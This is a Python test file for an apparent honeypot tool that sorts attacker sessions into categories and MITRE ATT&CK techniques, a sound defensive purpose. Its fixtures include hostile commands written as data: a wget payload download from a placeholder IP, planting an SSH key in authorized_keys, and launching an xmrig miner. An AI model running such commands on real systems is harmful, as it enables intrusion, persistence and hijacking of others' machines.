# Tests for attack labelling. Each case is a tiny fake session shaped like
# what parse.build_sessions returns.

from collector.label import TECHNIQUES, label
from collector.parse import new_session


def session(logins=(), logged_in=False, commands=(), files=()):
    s = new_session("x")
    s["logins"] = [{"username": "root", "password": p, "success": False} for p in logins]
    s["logged_in"] = logged_in
    s["commands"] = list(commands)
    s["files"] = list(files)
    return s


def test_connect_and_leave_is_a_scan():
    assert label(session()) == ("scan", [])


def test_only_failed_passwords_is_brute_force():
    kind, t = label(session(logins=["123456", "admin"]))
    assert kind == "brute_force"
    assert t == ["T1110"]


def test_looking_around_is_recon():
    kind, t = label(session(logins=["1"], logged_in=True, commands=["uname -a", "lspci"]))
    assert kind == "recon"
    assert "T1082" in t and "T1078" in t


def test_shell_tricks_are_flagged_as_honeypot_checks():
    kind, t = label(session(logged_in=True, commands=["value=$((19+23)); echo $value"]))
    assert kind == "honeypot_check"
    assert "T1497" in t


def test_wget_or_dropped_file_is_malware_drop():
    assert label(session(logged_in=True, commands=["wget http://203.0.113.xx/x.sh"]))[0] == "malware_drop"
    assert label(session(logged_in=True, files=[{"sha256": "abc"}]))[0] == "malware_drop"


def test_planting_an_ssh_key_counts():
    kind, t = label(session(logged_in=True, commands=["echo ssh-rsa AAA >> ~/.ssh/authorized_keys"]))
    assert kind == "malware_drop"
    assert "T1098.004" in t


def test_miner_beats_everything_else():
    kind, t = label(session(logged_in=True, commands=["wget x", "./xmrig -o stratum+tcp://pool:3333"]))
    assert kind == "miner"
    assert "T1496" in t


def test_every_technique_has_a_name():
    all_ids = set()
    for s in [session(logins=["a"], logged_in=True, commands=["uname", "wget x", "authorized_keys", "xmrig", "v=outer"])]:
        all_ids |= set(label(s)[1])
    assert all_ids <= set(TECHNIQUES)